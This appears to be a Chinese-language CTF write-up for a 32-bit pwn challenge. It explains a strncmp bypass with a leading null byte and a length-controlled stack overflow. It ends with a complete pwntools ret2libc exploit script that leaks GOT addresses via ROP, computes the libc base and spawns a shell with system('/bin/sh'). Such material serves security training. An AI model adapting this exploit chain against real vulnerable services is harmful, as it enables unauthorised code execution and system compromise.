

- [[#基础分析|基础分析]]
- [[#关键知识点拓展|关键知识点拓展]]
- [[#exp：|exp：]]


- 这里远程没打通很有可能是 libc 版本不匹配
- 眼瞎了，题目给 libc 了


# 基础分析

![Pasted image 20260414211638.png](<../pictures/Pasted image 20260414211638.png>)

![Pasted image 20260414211646.png](<../pictures/Pasted image 20260414211646.png>)

![Pasted image 20260414211734.png](<../pictures/Pasted image 20260414211734.png>)

观察leak，并分析程序逻辑，可以得出通过控制sub_804871F函数的v5就可以控制后续第二个函数可输入的字符数，从而实现栈溢出。

![26788ae78aad2c69bbea74534405998a.jpg](<../pictures/26788ae78aad2c69bbea74534405998a.jpg>)

部分分析可以见上：

---




# 关键知识点拓展

如果read函数被指定到变量，变量存储的就是用户输入的字符数

sprintf(s, "%ld", a1) 是将a1转换成字符存储在 s char 数组

buf\[\v5 - 1] = 0 是将这个字符串末尾的\n换成 \x00

strncmp函数在比较时， strncmp(buf, s, v1)，v1是比较的字符数，当 v1 为0时，返回null，若buf > s(ASCII)，返回值＞0，反之亦如此（此题中可以借此特性绕过，输入第一个字符为\x00即可）






# exp：

```python
from pwn import *
from LibcSearcher import *

context(arch='i386', os='linux', log_level='debug')

p = process('./pwn')
# p = remote('node5.buuoj.cn', 28886)
elf = ELF('./pwn')
libc = ELF('/lib/i386-linux-gnu/libc.so.6')

write_got = elf.got['write']
write_plt = elf.plt['write']
sprintf_got = elf.got['sprintf']
pop3_ret = 0x080488f9
main_addr = 0x8048825

p.sendline(b'\x00'+b'a'*6+b'\xff')

p.recv()

payload = b'a' * 0xE7 + p32(0)
payload += p32(write_plt) + p32(pop3_ret)
payload += p32(1) + p32(write_got) + p32(4)
payload += p32(write_plt) + p32(pop3_ret)
payload += p32(1) + p32(sprintf_got) + p32(4)
payload += p32(main_addr)

p.sendline(payload)

leak_addr = u32(p.recv(4))
leak_addr2 = u32(p.recv(4))
print(leak_addr, leak_addr2)
base_addr = leak_addr - libc.symbols['write']
base_addr = leak_addr2 - libc.symbols['sprintf']
# libc = LibcSearcher('write', leak_addr)
# libc.add_condition('sprintf', leak_addr2)

libc.address = base_addr
system = libc.symbols['system']
binsh = next(libc.search(b'/bin/sh'))
# system = libc.dump('system')
# binsh = libc.dump('str_bin_sh')
payload = b'a' * 0xE7 + p32(0)
payload += p32(system) + p32(0) + p32(binsh)

p.sendline(b'\x00'+b'a'*6+b'\xff')
p.recv()
p.sendline(payload)
p.interactive()

```